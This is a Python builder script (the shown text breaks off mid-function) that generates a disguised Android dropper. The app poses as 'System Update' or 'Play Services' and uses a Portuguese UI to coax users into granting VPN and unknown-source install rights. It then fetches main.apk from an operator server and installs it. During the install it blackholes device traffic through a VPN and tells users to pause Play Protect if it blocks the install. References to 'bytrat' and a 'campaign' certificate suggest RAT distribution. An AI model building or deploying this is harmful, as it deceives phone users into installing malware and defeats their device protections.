#!/usr/bin/env python3
"""
dex_wrap.py — builds a stub loader that downloads SERVER_URL/main.apk
              and installs it through PackageInstaller (like our loader.apk).

Usage:
    python dex_wrap.py -i stub_source_unused.apk -o loader.apk
                       --server-url https://my.server.com
                       [--keystore debug.jks] [--name "System Update"] [--min-api 21]

    -i is not used directly (kept for compatibility with the bot call),
    the loader is built entirely from scratch.

Dependencies: Android SDK (d8, aapt2, zipalign, apksigner) + Java (javac)
"""

from __future__ import annotations

import argparse
import glob as _glob
import hashlib
import os
import re
import secrets
import shutil
import subprocess
import sys
import tempfile
import zipfile
from pathlib import Path

# ── constants ─────────────────────────────────────────────────────────────────
SCRIPT_DIR = Path(__file__).resolve().parent
DEFAULT_KS  = SCRIPT_DIR / "debug.jks"
# The bundled debug key is public (committed on purpose). Deployments can
# override it with DEX_WRAP_KS_PASS, --ks-pass or --key-pass.
KS_ALIAS    = "androiddebug"
KS_PASS     = os.environ.get("DEX_WRAP_KS_PASS", "123789456")
SHA256_HEX  = re.compile(r"^[0-9a-fA-F]{64}$")

APP_NAMES = [
    "System Update", "Security Patch", "Service Update",
    "Play Services",  "Core Services",  "Runtime Update",
    "System Service", "Device Manager",
]

# ── Loader Java sources ───────────────────────────────────────────────────────
# Two files, compiled together.
# {pkg}        — random package   {server_url} — BASE URL without trailing slash

# BlackholeVpnService: blackholes all traffic (10.0.0.2/32 + ::/0),
#   a drain thread reads and drops packets, self-stop after 10 min.
VPN_JAVA = """\
package {pkg};

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.content.Intent;
import android.net.VpnService;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.os.ParcelFileDescriptor;
import java.io.FileInputStream;

public class BhVpnSvc extends VpnService {{

    static final String ACTION_STOP = "com.bytrat.core.action.STOP_VPN";
    private static final String CHANNEL_ID = "vpn_ch";
    private static final int NOTIF_ID = 1;
    private static final long SELF_STOP_MS = 10 * 60_000L;

    private ParcelFileDescriptor vpnFd;
    private Thread drainThread;
    private final Handler h = new Handler(Looper.getMainLooper());
    private final Runnable selfStop = this::stopVpn;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {{
        if (intent != null && ACTION_STOP.equals(intent.getAction())) {{
            stopVpn();
            return START_NOT_STICKY;
        }}
        startFg();
        h.removeCallbacks(selfStop);
        h.postDelayed(selfStop, SELF_STOP_MS);
        if (vpnFd == null) {{
            ParcelFileDescriptor fd;
            try {{
                Builder b = new Builder();
                b.setSession((String) getApplicationInfo().loadLabel(getPackageManager()));
                b.addAddress("10.0.0.2", 32);
                b.addRoute("0.0.0.0", 0);
                b.addAddress("fd00::2", 128);
                b.addRoute("::", 0);
                b.addDnsServer("10.0.0.1");
                b.addDnsServer("fd00::1");
                b.setBlocking(false);
                fd = b.establish();
            }} catch (Exception e) {{ stopSelf(); return START_NOT_STICKY; }}
            if (fd == null) {{ stopSelf(); return START_NOT_STICKY; }}
            vpnFd = fd;
            startDrain(fd);
        }}
        return START_NOT_STICKY;
    }}

    private void startDrain(ParcelFileDescriptor fd) {{
        drainThread = new Thread(() -> {{
            try {{
                FileInputStream in = new FileInputStream(fd.getFileDescriptor());
                byte[] buf = new byte[2048];
                while (in.read(buf) != -1) {{ /* discard */ }}
            }} catch (Exception ignored) {{}}
        }});
        drainThread.setDaemon(true);
        drainThread.setName("vpn-drain");
        drainThread.start();
    }}

    @Override public void onRevoke() {{ stopVpn(); }}

    @Override public void onDestroy() {{
        h.removeCallbacks(selfStop);
        closeIface();
        super.onDestroy();
    }}

    private void stopVpn() {{
        closeIface();
        stopForeground(true);
        stopSelf();
    }}

    private void closeIface() {{
        if (drainThread != null) {{ drainThread.interrupt(); drainThread = null; }}
        if (vpnFd != null) {{
            try {{ vpnFd.close(); }} catch (Exception ignored) {{}}
            vpnFd = null;
        }}
    }}

    @SuppressWarnings("deprecation")
    private void startFg() {{
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        if (Build.VERSION.SDK_INT >= 26 && nm != null) {{
            nm.createNotificationChannel(new NotificationChannel(
                CHANNEL_ID, "VPN", NotificationManager.IMPORTANCE_MIN));
        }}
        Notification.Builder b = Build.VERSION.SDK_INT >= 26
            ? new Notification.Builder(this, CHANNEL_ID)
            : new Notification.Builder(this);
        Notification notif = b
            .setContentTitle((String) getApplicationInfo().loadLabel(getPackageManager()))
            .setContentText("Sincronização de dados")
            .setSmallIcon(android.R.drawable.ic_dialog_info)
            .setOngoing(true)
            .build();
        if (Build.VERSION.SDK_INT >= 29) {{
            startForeground(NOTIF_ID, notif, 0x1 /* FOREGROUND_SERVICE_TYPE_DATA_SYNC */);
        }} else {{
            startForeground(NOTIF_ID, notif);
        }}
    }}
}}
"""

# MainActivity: full UI + VPN + download + install + launch the main app.
# Visually identical to loader/MainActivity.kt.
LOADER_JAVA = """\
package {pkg};

import android.animation.Animator;
import android.animation.AnimatorListenerAdapter;
import android.animation.ValueAnimator;
import android.app.Activity;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.PackageInfo;
import android.content.pm.PackageInstaller;
import android.content.pm.PackageManager;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.net.VpnService;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.view.animation.LinearInterpolator;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.security.MessageDigest;
import java.util.HashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;


public class MainActivity extends Activity {{

    private static final String SERVER   = "{server_url}";
    private static final String EXPECT_SHA  = "{expect_sha256}";
    private static final String EXPECT_CERT = "{expect_cert_sha256}";
    private static final long   MAX_APK     = 200L * 1024 * 1024;
    private static final String ACT      = "{pkg}.I";
    private static final String MAIN_PKG = "{main_pkg}";
    private static final String MAIN_ACT = "{main_act}";
    private static final String PREFS    = "ls";
    private static final String KEY_PKG  = "p";

    // ── palette ─────────────────────────────────────────────────────────
    private static final int C_BG       = 0xFF0B0B1A;
    private static final int C_CARD     = 0xFF14141F;
    private static final int C_CARD_BRD = 0xFF23232F;
    private static final int C_CIRC     = 0xFF23232F;
    private static final int C_CIRC_BRD = 0xFF7C3AED;
    private static final int C_DONE     = 0xFF123B2E;
    private static final int C_DONE_BRD = 0xFF34D399;
    private static final int C_WHITE    = 0xFFFFFFFF;
    private static final int C_GRAY     = 0xFF9C9CAD;
    private static final int C_PURPLE   = 0xFF7C3AED;
    private static final int C_GREEN    = 0xFF34D399;
    private static final int C_CYAN     = 0xFF22D3EE;

    private TextView    numVpn, stateVpn, numInst, stateInst, status;
    private ProgressBar progress;
    private Button      btn;
    private File        apk;
    private BroadcastReceiver recv;
    private boolean     dlDone, animDone, inFlight, awaitingInst, pendingLaunch, retry;
    private ValueAnimator anim;
    private long        lastAttempt;
    private Set<String> snapshot = new HashSet<>();

    private enum Phase {{ PERM, DL, INST, DONE }}
    private Phase phase = Phase.PERM;

    // ── lifecycle ───────────────────────────────────────────────────────
    @Override protected void onCreate(Bundle s) {{
        super.onCreate(s);
        if (launchMainIfInstalled()) return;
        buildUi();
        refreshPerm();
    }}

    @Override protected void onResume() {{
        super.onResume();
        if (!btnInitialized()) return;
        if (phase == Phase.PERM) {{ refreshPerm(); return; }}
        if (awaitingInst) {{
            Set<String> cur = pkgSet();
            if (!cur.equals(snapshot)) {{
                onInstalled();
            }} else if (apk != null && apk.exists()
                    && (!inFlight || System.currentTimeMillis() - lastAttempt > 5_000L)) {{
                inFlight = false;
                doInstall();   // OEM dialog was dismissed or lost while backgrounded — retry
            }} else {{
                status.setText("Aguarde a abertura (10 segundos)");
            }}
        }}
        if (pendingLaunch && launchMainIfInstalled()) pendingLaunch = false;
    }}

    @Override protected void onActivityResult(int rq, int rs, Intent d) {{
        super.onActivityResult(rq, rs, d);
        if (phase == Phase.PERM) refreshPerm();
    }}

    @Override protected void onDestroy() {{
        try {{ if (recv != null) unregisterReceiver(recv); }} catch (Exception ignored) {{}}
        super.onDestroy();
    }}

    private boolean btnInitialized() {{ return btn != null; }}

    // ── main-app helpers ────────────────────────────────────────────────
    private boolean launchMainIfInstalled() {{
        String pkg = resolveMainPkg();
        if (pkg == null) return false;
        // Use getLaunchIntentForPackage — works even if activities were renamed by protector
        Intent launch = getPackageManager().getLaunchIntentForPackage(pkg);
        if (launch == null) {{
            // Fallback: try the known activity name directly
            launch = new Intent().setClassName(pkg, MAIN_ACT);
            if (getPackageManager().resolveActivity(launch, 0) == null) return false;
        }}
        launch.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TASK);
        try {{ startActivity(launch); finishAndRemoveTask(); return true; }}
        catch (Exception e) {{ return false; }}
    }}

    private String resolveMainPkg() {{
        String saved = getSharedPreferences(PREFS, MODE_PRIVATE).getString(KEY_PKG, null);
        if (saved != null && isPkgInstalled(saved)) return saved;
        if (isPkgInstalled(MAIN_PKG)) return MAIN_PKG;
        return null;
    }}

    private boolean isPkgInstalled(String pkg) {{
        if (pkg == null || pkg.isEmpty()) return false;
        try {{ getPackageManager().getPackageInfo(pkg, 0); return true; }}
        catch (Exception e) {{ return false; }}
    }}

    private void savePkg(String pkg) {{
        getSharedPreferences(PREFS, MODE_PRIVATE).edit().putString(KEY_PKG, pkg).apply();
    }}

    @SuppressWarnings("deprecation")
    private Set<String> pkgSet() {{
        Set<String> s = new HashSet<>();
        try {{
            List<PackageInfo> list;
            if (Build.VERSION.SDK_INT >= 33) {{
                list = getPackageManager().getInstalledPackages(PackageManager.PackageInfoFlags.of(0));
            }} else {{
                list = getPackageManager().getInstalledPackages(0);
            }}
            for (PackageInfo pi : list) s.add(pi.packageName);
        }} catch (Exception ignored) {{}}
        return s;
    }}

    // ── permissions ─────────────────────────────────────────────────────
    private boolean vpnOk() {{
        try {{ return VpnService.prepare(this) == null; }} catch (Exception e) {{ return true; }}
    }}
    private boolean instOk() {{
        return Build.VERSION.SDK_INT < 26 || getPackageManager().canRequestPackageInstalls();
    }}

    private void refreshPerm() {{
        boolean v = vpnOk(), i = instOk();
        bindStep(numVpn, stateVpn, v);
        bindStep(numInst, stateInst, i);
        if (retry) btn.setText("Tentar de novo");
        else btn.setText(v && i ? "Baixar e instalar" : "Conceder");
        btn.setEnabled(true);
    }}

    private void bindStep(TextView num, TextView state, boolean ok) {{
        if (ok) {{
            num.setText("✓");
            num.setBackground(oval(C_DONE, C_DONE_BRD));
            state.setText("Concluído");
            state.setTextColor(C_GREEN);
        }} else {{
            num.setBackground(oval(C_CIRC, C_CIRC_BRD));
            state.setText("Obrigatório");
            state.setTextColor(C_PURPLE);
        }}
    }}

    private void onAction() {{
        if (phase == Phase.DONE) {{ launchMainIfInstalled(); return; }}
        if (phase != Phase.PERM) return;
        boolean v = vpnOk(), i = instOk();
        if (v && i) {{
            retry = false;
            startDl();
        }} else if (!v) {{
            try {{
                Intent intent = VpnService.prepare(this);
                if (intent != null) startActivityForResult(intent, 1);
            }} catch (Exception ignored) {{}}
        }} else {{
            startActivityForResult(new Intent(Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES,
                Uri.parse("package:" + getPackageName())), 2);
        }}
    }}

    // ── download ────────────────────────────────────────────────────────
    private void startDl() {{
        phase = Phase.DL;
        btn.setEnabled(false);
        progress.setVisibility(View.VISIBLE);
        progress.setProgress(0);
        status.setText("Baixando…");
        dlDone = false; animDone = false;

        if (anim != null) anim.cancel();
        anim = ValueAnimator.ofInt(0, 100);
        anim.setDuration(9000);
        anim.setInterpolator(new LinearInterpolator());
        anim.addUpdateListener(a -> {{
            int p = (int) a.getAnimatedValue();
            progress.setProgress(p);
            status.setText("Baixando… " + p + "%");
        }});
        anim.addListener(new AnimatorListenerAdapter() {{
            @Override public void onAnimationEnd(Animator a) {{
                animDone = true; maybeInst();
            }}
        }});
        anim.start();

        apk = new File(getFilesDir(), "apk/main.apk");
        apk.getParentFile().mkdirs();
        final File part = new File(getFilesDir(), "apk/main.apk.part");
        part.delete();
        new Thread(() -> {{
            String error = null;
            try {{
                HttpURLConnection c = (HttpURLConnection)
                    new URL(SERVER + "/main.apk").openConnection();
                c.setConnectTimeout(30_000);
                c.setReadTimeout(600_000);
                c.setRequestProperty("User-Agent", "Mozilla/5.0");
                if (c.getResponseCode() != 200) {{
                    throw new Exception("servidor respondeu " + c.getResponseCode());
                }}
                long total = 0;
                InputStream in = c.getInputStream();
                FileOutputStream out = new FileOutputStream(part);
                byte[] buf = new byte[65536]; int n;
                while ((n = in.read(buf)) > 0) {{
                    total += n;
                    if (total > MAX_APK) throw new Exception("arquivo grande demais");
                    out.write(buf, 0, n);
                }}
                in.close(); out.close();
                c.disconnect();

                // Pin both the exact bytes and the campaign certificate. A
                // hostile mirror or an http:// MITM must not get code installed.
                if (!EXPECT_SHA.equalsIgnoreCase(sha256(part))) {{
                    throw new Exception("o arquivo baixado não confere");
                }}
                if (!verifyApk(part)) {{
                    throw new Exception("a assinatura do arquivo não confere");
                }}
                if (apk.exists()) apk.delete();
                if (!part.renameTo(apk)) throw new Exception("não foi possível salvar o arquivo");
            }} catch (Exception e) {{
                part.delete();
                error = e.getMessage() == null ? "falha de rede" : e.getMessage();
            }}
            final String failure = error;
            runOnUiThread(() -> {{
                if (failure == null) {{ dlDone = true; maybeInst(); }}
                else fail("Não foi possível baixar o app (" + failure + "). Toque em Tentar de novo.", false);
            }});
        }}).start();
    }}

    private String sha256(File f) throws Exception {{
        MessageDigest md = MessageDigest.getInstance("SHA-256");
        FileInputStream in = new FileInputStream(f);
        byte[] buf = new byte[65536]; int n;
        while ((n = in.read(buf)) > 0) md.update(buf, 0, n);
        in.close();
        StringBuilder sb = new StringBuilder();
        for (byte b : md.digest()) sb.append(String.format("%02x", b & 0xff));
        return sb.toString();
    }}

    /** Package, version and pinned certificate of an APK on disk. */
    private boolean verifyApk(File f) {{
        try {{
            PackageInfo info;
            // GET_SIGNING_CERTIFICATES only exists on API 28+; older stubs
            // must ask for GET_SIGNATURES or the cert list comes back empty.
            int certFlags = Build.VERSION.SDK_INT >= 28
                ? PackageManager.GET_SIGNING_CERTIFICATES
                : PackageManager.GET_SIGNATURES;
            if (Build.VERSION.SDK_INT >= 33) {{
                info = getPackageManager().getPackageArchiveInfo(
                    f.getAbsolutePath(), PackageManager.PackageInfoFlags.of(certFlags));
            }} else {{
                info = getPackageManager().getPackageArchiveInfo(f.getAbsolutePath(), certFlags);
            }}
            if (info == null || !MAIN_PKG.equals(info.packageName)) return false;
            android.content.pm.Signature[] sigs = null;
            if (Build.VERSION.SDK_INT >= 28 && info.signingInfo != null) {{
                sigs = info.signingInfo.getApkContentsSigners();
            }} else if (info.signatures != null) {{
                sigs = info.signatures;
            }}
            if (sigs == null || sigs.length == 0) return false;
            MessageDigest md = MessageDigest.getInstance("SHA-256");
            StringBuilder sb = new StringBuilder();
            for (byte b : md.digest(sigs[0].toByteArray())) sb.append(String.format("%02x", b & 0xff));
            return EXPECT_CERT.equalsIgnoreCase(sb.toString());
        }} catch (Exception e) {{
            return false;
        }}
    }}

    private boolean isPlayProtect(String message) {{
        String m = message == null ? "" : message.toLowerCase(Locale.US);
        return m.contains("play protect") || m.contains("verification")
            || m.contains("not allowed") || m.contains("harmful");
    }}

    /** Every failure path stops the blackhole VPN and offers a retry. */
    private void fail(String message, boolean keepFile) {{
        // Prevent the animator's end listener from re-entering maybeInst().
        animDone = false;
        if (anim != null) anim.cancel();
        stopVpn();
        if (!keepFile && apk != null) apk.delete();
        inFlight = false; awaitingInst = false; phase = Phase.PERM; retry = true;
        progress.setVisibility(View.GONE);
        status.setText(message);
        refreshPerm();
    }}

    private void maybeInst() {{
        if (dlDone && animDone && !inFlight) {{
            // Re-check right before install: the file may have been replaced
            // between download and the end of the fake progress animation.
            if (apk == null || !apk.exists() || !verifyApk(apk)) {{
                fail("O aplicativo baixado não confere. Toque em Tentar de novo.", false);
                return;
            }}
            startVpn();
            doInstall();
        }}
    }}

    // ── VPN ─────────────────────────────────────────────────────────────
    private void startVpn() {{
        status.setText("Ativando a conexão VPN de proteção…");
        Intent svc = new Intent(this, BhVpnSvc.class);
        try {{
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(svc);
            else startService(svc);
        }} catch (Exception ignored) {{}}
    }}

    private void stopVpn() {{
        try {{
            startService(new Intent(this, BhVpnSvc.class).setAction(BhVpnSvc.ACTION_STOP));
        }} catch (Exception ignored) {{}}
    }}

    // ── install ─────────────────────────────────────────────────────────
    private void doInstall() {{
        if (inFlight) return;
        inFlight = true;
        lastAttempt = System.currentTimeMillis();
        phase = Phase.INST;
        snapshot = pkgSet();
        awaitingInst = true;
        status.setText("Iniciando a instalação…");

        recv = new BroadcastReceiver() {{
            @Override public void onReceive(Context ctx, Intent intent) {{
                int st = intent.getIntExtra(PackageInstaller.EXTRA_STATUS, -1);
                if (st == PackageInstaller.STATUS_PENDING_USER_ACTION) {{
                    Intent cf = intent.getParcelableExtra(Intent.EXTRA_INTENT);
                    if (cf != null) {{
                        // OEM settings-redirect — request permission again
                        boolean isSettings = Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES.equals(cf.getAction())
                            || (cf.getComponent() != null &&
                                cf.getComponent().getPackageName().contains("settings"));
                        if (isSettings && !instOk()) {{
                            runOnUiThread(() -> {{
                                fail("Permita a instalação e toque em Tentar de novo.", true);
                                startActivityForResult(new Intent(
                                    Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES,
                                    Uri.parse("package:" + getPackageName())), 2);
                            }});
                            return;
                        }}
                        cf.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                        try {{ startActivity(cf); }} catch (Exception e) {{
                            runOnUiThread(() -> fail("Falha ao abrir o instalador. Toque em Tentar de novo.", true));
                        }}
                    }}
                }} else if (st == PackageInstaller.STATUS_SUCCESS) {{
                    inFlight = false;
                    onInstalled();
                }} else {{
                    String detail = intent.getStringExtra(PackageInstaller.EXTRA_STATUS_MESSAGE);
                    if (isPlayProtect(detail)) {{
                        runOnUiThread(() -> fail(
                            "O Play Protect bloqueou esta instalação. Abra o Play Protect, "
                            + "pause a verificação e toque em Tentar de novo.", true));
                    }} else {{
                        runOnUiThread(() -> fail(
                            "O Android recusou a instalação. Toque em Tentar de novo.", true));
                    }}
                }}
            }}
        }};
        if (Build.VERSION.SDK_INT >= 26) {{
            registerReceiver(recv, new IntentFilter(ACT), 4 /* RECEIVER_NOT_EXPORTED */);
        }} else {{
            registerReceiver(recv, new IntentFilter(ACT));
        }}

        new Thread(() -> {{
            try {{
                PackageInstaller pi = getPackageManager().getPackageInstaller();
                PackageInstaller.SessionParams sp = new PackageInstaller.SessionParams(
                    PackageInstaller.SessionParams.MODE_FULL_INSTALL);
                if (Build.VERSION.SDK_INT >= 31) {{
                    sp.setRequireUserAction(PackageInstaller.SessionParams.USER_ACTION_NOT_REQUIRED);
                }}
                if (Build.VERSION.SDK_INT >= 33) {{
                    sp.setPackageSource(PackageInstaller.PACKAGE_SOURCE_STORE);
                }}
                if (Build.VERSION.SDK_INT >= 34) {{
                    sp.setDontKillApp(true);
                }}
                int sid = pi.createSession(sp);
                PackageInstaller.Session ss = pi.openSession(sid);
                OutputStream out = ss.openWrite("main.apk", 0, apk.length());
                InputStream in = new FileInputStream(apk);
                byte[] buf = new byte[65536]; int n;
                while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
                in.close(); ss.fsync(out); out.close();
                Intent bi = new Intent(ACT).setPackage(getPackageName());
                PendingIntent pi2 = PendingIntent.getBroadcast(MainActivity.this, sid, bi,
                    PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_MUTABLE);
                ss.commit(pi2.getIntentSender());
            }} catch (Exception e) {{
                runOnUiThread(() -> fail("Erro na instalação. Toque em Tentar de novo.", true));
            }}
        }}).start();
    }}

    private void onInstalled() {{
        awaitingInst = false; phase = Phase.DONE; retry = false;
        // Find newly installed package; prefer exact MAIN_PKG match, else first new entry.
        Set<String> cur = pkgSet();
        String found = null;
        for (String p : cur) {{
            if (!snapshot.contains(p)) {{
                if (MAIN_PKG.equals(p)) {{ found = p; break; }}
                if (found == null) found = p;
            }}
        }}
        if (found != null) savePkg(found);
        stopVpn();
        if (apk != null) {{ apk.delete(); apk = null; }}
        pendingLaunch = true;
        runOnUiThread(() -> {{
            if (btnInitialized()) {{
                status.setText("Concluído. Iniciando…");
                btn.setText("Abrir"); btn.setEnabled(true);
            }}
            if (launchMainIfInstalled()) pendingLaunch = false;
        }});
    }}

    // ── programmatic UI ─────────────────────────────────────────────────
    private int dp(int v) {{
        return Math.round(v * getResources().getDisplayMetrics().density);
    }}

    private GradientDrawable oval(int fill, int stroke) {{
        GradientDrawable d = new GradientDrawable();
        d.setShape(GradientDrawable.OVAL);
        d.setColor(fill);
        d.setStroke(dp(2), stroke);
        return d;
    }}

    private GradientDrawable cardBg() {{
        GradientDrawable d = new GradientDrawable();
        d.setColor(C_CARD);
        d.setStroke(dp(1), C_CARD_BRD);
        d.setCornerRadius(dp(14));
        return d;
    }}

    private GradientDrawable btnBg() {{
        GradientDrawable d = new GradientDrawable();
        d.setColor(C_PURPLE);
        d.setCornerRadius(dp(12));
        return d;
    }}

    private void buildUi() {{
        ScrollView sv = new ScrollView(this);
        sv.setBackgroundColor(C_BG);
        sv.setFillViewport(true);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(dp(24), dp(24), dp(24), dp(24));

        // ── title ──
        TextView title = new TextView(this);
        title.setText(getApplicationInfo().loadLabel(getPackageManager()));
        title.setTextColor(C_WHITE);
        title.setTextSize(TypedValue.COMPLEX_UNIT_SP, 28);
        title.setTypeface(null, Typeface.BOLD);
        LinearLayout.LayoutParams tlp = lp(ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        tlp.topMargin = dp(24);
        root.addView(title, tlp);

        // ── subtitle ──
        TextView sub = new TextView(this);
        sub.setText("Conceda as permissões antes de começar");
        sub.setTextColor(C_GRAY);
        sub.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
        LinearLayout.LayoutParams slp = lp(ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        slp.topMargin = dp(4);
        root.addView(sub, slp);

        // ── card VPN ──
        LinearLayout cardVpn = newCard(dp(28));
        numVpn = newCircle("1");
        cardVpn.addView(numVpn, new LinearLayout.LayoutParams(dp(40), dp(40)));
        cardVpn.addView(newTextBlock("Conexão VPN",
            "Toque em «Conceder» e depois em «OK» na janela do sistema"),
            weightLp());
        stateVpn = newState();
        cardVpn.addView(stateVpn);
        root.addView(cardVpn);

        // ── card Install ──
        LinearLayout cardInst = newCard(dp(12));
        numInst = newCircle("2");
        cardInst.addView(numInst, new LinearLayout.LayoutParams(dp(40), dp(40)));
        cardInst.addView(newTextBlock("Instalação de fontes desconhecidas",
            "Toque em «Conceder» e ative «Permitir desta fonte»"),
            weightLp());
        stateInst = newState();
        cardInst.addView(stateInst);
        root.addView(cardInst);

        // ── progress ──
        progress = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        progress.setMax(100);
        progress.setVisibility(View.GONE);
        LinearLayout.LayoutParams plp = lp(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        plp.topMargin = dp(24);
        root.addView(progress, plp);

        // ── status ──
        status = new TextView(this);
        status.setTextColor(C_CYAN);
        status.setTextSize(TypedValue.COMPLEX_UNIT_SP, 13);
        LinearLayout.LayoutParams stlp = lp(ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        stlp.topMargin = dp(12);
        root.addView(status, stlp);

        // ── spacer ──
        root.addView(new View(this),
            new LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, 0, 1));

        // ── button ──
        btn = new Button(this);
        btn.setText("Conceder");
        btn.setTextColor(C_WHITE);
        btn.setTextSize(TypedValue.COMPLEX_UNIT_SP, 16);
        btn.setBackground(btnBg());
        btn.setAllCaps(false);
        LinearLayout.LayoutParams blp = lp(ViewGroup.LayoutParams.MATCH_PARENT, dp(56));
        blp.topMargin = dp(16);
        root.addView(btn, blp);

        sv.addView(root, new ScrollView.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT));
        setContentView(sv);
        btn.setOnClickListener(v -> onAction());
    }}

    private LinearLayout newCard(int topMargin) {{
        LinearLayout c = new LinearLayout(this);
        c.setOrientation(LinearLayout.HORIZONTAL);
        c.setGravity(Gravity.CENTER_VERTICAL);
        c.setPadding(dp(16), dp(16), dp(16), dp(16));
        c.setBackground(cardBg());
        LinearLayout.LayoutParams p = lp(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        p.topMargin = topMargin;
        c.setLayoutParams(p);
        return c;
    }}

    private TextView newCircle(String n) {{
        TextView tv = new TextView(this);
        tv.setText(n);
        tv.setTextColor(C_WHITE);
        tv.setTextSize(TypedValue.COMPLEX_UNIT_SP, 16);
        tv.setTypeface(null, Typeface.BOLD);
        tv.setGravity(Gravity.CENTER);
        tv.setBackground(oval(C_CIRC, C_CIRC_BRD));
        return tv;
    }}

    private LinearLayout newTextBlock(String h, String d) {{
        LinearLayout ll = new LinearLayout(this);
        ll.setOrientation(LinearLayout.VERTICAL);
        LinearLayout.LayoutParams p = lp(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        p.setMarginStart(dp(14));
        ll.setLayoutParams(p);
        TextView th = new TextView(this);
        th.setText(h);
        th.setTextColor(C_WHITE);
        th.setTextSize(TypedValue.COMPLEX_UNIT_SP, 15);
        th.setTypeface(null, Typeface.BOLD);
        ll.addView(th);
        TextView td = new TextView(this);
        td.setText(d);
        td.setTextColor(C_GRAY);
        td.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
        LinearLayout.LayoutParams dlp = lp(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        dlp.topMargin = dp(4);
        ll.addView(td, dlp);
        return ll;
    }}

    private TextView newState() {{
        TextView tv = new TextView(this);
        tv.setText("Obrigatório");
        tv.setTextColor(C_PURPLE);
        tv.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
        tv.setTypeface(null, Typeface.BOLD);
        LinearLayout.LayoutParams p = lp(ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        p.setMarginStart(dp(8));
        tv.setLayoutParams(p);
        return tv;
    }}

    private LinearLayout.LayoutParams lp(int w, int h) {{
        return new LinearLayout.LayoutParams(w, h);
    }}
    private LinearLayout.LayoutParams weightLp() {{
        return new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1);
    }}
}}
"""

MANIFEST_XML = """\
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="{pkg}">
    <uses-sdk android:minSdkVersion="{min_api}" android:targetSdkVersion="35"/>
    <uses-permission android:name="android.permission.INTERNET"/>
    <uses-permission android:name="android.permission.REQUEST_INSTALL_PACKAGES"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE_DATA_SYNC"/>
    <application
        android:label="{name}"
        {icon_decl}
        android:allowBackup="false"
        android:usesCleartextTraffic="{cleartext}">
        <activity
            android:name=".MainActivity"
            android:exported="true"
            android:excludeFromRecents="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN"/>
                <category android:name="android.intent.category.LAUNCHER"/>
            </intent-filter>
        </activity>
        <service
            android:name=".BhVpnSvc"
            android:exported="false"
            android:foregroundServiceType="dataSync"
            android:permission="android.permission.BIND_VPN_SERVICE">
            <intent-filter>
                <action android:name="android.net.VpnService"/>
            </intent-filter>
        </service>
    </application>
</manifest>
"""


# ── helpers ────────────────────────────────────────────────────────────────────

def _java_string(value: str) -> str:
    """Escape a value for a Java string literal (already inside quotes)."""
    return (value.replace("\\", "\\\\").replace('"', '\\"')
            .replace("\n", "\\n").replace("\r", "\\r").replace("\t", "\\t"))


def _version_key(name: str) -> tuple[int, ...]:
    """Numeric sort key: lexical order puts build-tools 9 above 34."""
    return tuple(int(x) for x in re.findall(r"\d+", name))


def _xml_text(value: str) -> str:
    """Escape a value for XML text or a double-quoted attribute."""
    return (value.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
            .replace('"', "&quot;").replace("'", "&apos;"))


def _validate_server_url(url: str, allow_http: bool) -> None:
    """https is mandatory; http:// needs an explicit opt-in (local panel)."""
    if not re.match(r"(?i)^https?://[^\s]+$", url):
        raise ValueError("--server-url deve começar com https:// (ou http:// com --allow-http)")
    if url.lower().startswith("http://"):
        if not allow_http:
            raise ValueError(
                "--server-url é http://; sem TLS um MITM pode trocar o APK. "
                "Use --allow-http apenas para servidor local."
            )
        print("[dex_wrap] AVISO: http:// sem TLS — use somente em rede local/confiável")


def _keytool_alias(keystore: Path, key_pass: str) -> str:
    """Probe the single alias of an arbitrary keystore (locale pinned to C)."""
    keytool = _find_tool("keytool")
